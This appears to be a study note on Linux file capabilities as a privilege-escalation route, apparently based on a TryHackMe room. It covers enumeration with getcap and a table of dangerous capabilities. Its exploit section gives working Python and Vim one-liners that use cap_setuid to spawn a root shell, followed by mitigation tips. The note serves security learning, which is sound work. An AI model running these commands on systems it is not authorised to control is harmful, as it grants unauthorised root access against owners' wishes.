---
title: "Capabilities"
created: 2026-03-11
updated: 2026-12-24
type: concept
tags: [concept, enumeration, linux, privesc]
---

Linux splits root's power into separate **capabilities**. A binary can be given one of them instead of the SUID bit, for example `cap_net_raw` for `ping`. If a flexible program such as Python or Vim gets a powerful one, any user can use it to become root. A SUID search doesn't find these files.

# Find Them

```bash
getcap -r / 2>/dev/null
```

```
/usr/bin/python3.12 cap_setuid=ep
/usr/bin/ping cap_net_raw=ep
```

The letters after `=` are the sets the capability is in:

- **`p`** (permitted) — the process may use it.
- **`e`** (effective) — it is already active when the program starts. Without `e`, the program has to raise it itself.
- **`i`** (inheritable) — combined with the inheritable set of the process that starts it.

![A file with cap_setuid=ep gives the process an active capability, with =p it has to be raised first, and a copy made with cp has none](../../../Attachments/figures/capability-sets-exec.svg)

# Dangerous Capabilities

| Capability | Gives You |
|------------|-----------|
| `cap_setuid` | Change UID to 0, so a root shell |
| `cap_dac_read_search` | Read any file, such as `/etc/shadow` |
| `cap_dac_override` | Read and write any file |
| `cap_chown`, `cap_fowner` | Take over a file by changing its owner or mode |
| `cap_sys_admin` | A very broad set, including mounting file systems |
| `cap_sys_ptrace` | Inject code into other processes |
| `cap_sys_module` | Load a kernel module |

# Exploit It

Look the binary up on [GTFOBins](https://gtfobins.org/) and use its **Capabilities** entry. Two examples for `cap_setuid`:

```bash
python3 -c 'import os; os.setuid(0); os.execl("/bin/sh", "sh")'
```

```bash
vim -c ':py3 import os; os.setuid(0); os.execl("/bin/sh", "sh", "-c", "reset; exec sh")'
```

Vim needs Python support for this. Check with `vim --version | grep python`: `+python3` needs `:py3`, and `+python` needs `:py`.

Run the exact file that `getcap` listed. Capabilities belong to the file, and copying it drops them.

# Mitigation

- Remove a capability with `sudo setcap -r /path/to/binary`.
- Never give capabilities to interpreters, editors, or debuggers.

## Related Notes

- [[SUID & SGID Files]]
- [[Container Capabilities]] — the same idea inside containers
- [[Basic Enumeration]]

## References

- [Linux manual: capabilities(7)](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [GTFOBins: vim](https://gtfobins.org/gtfobins/vim/)
- Based on: TryHackMe, [*Linux Privilege Escalation*](https://tryhackme.com/room/linprivesc)
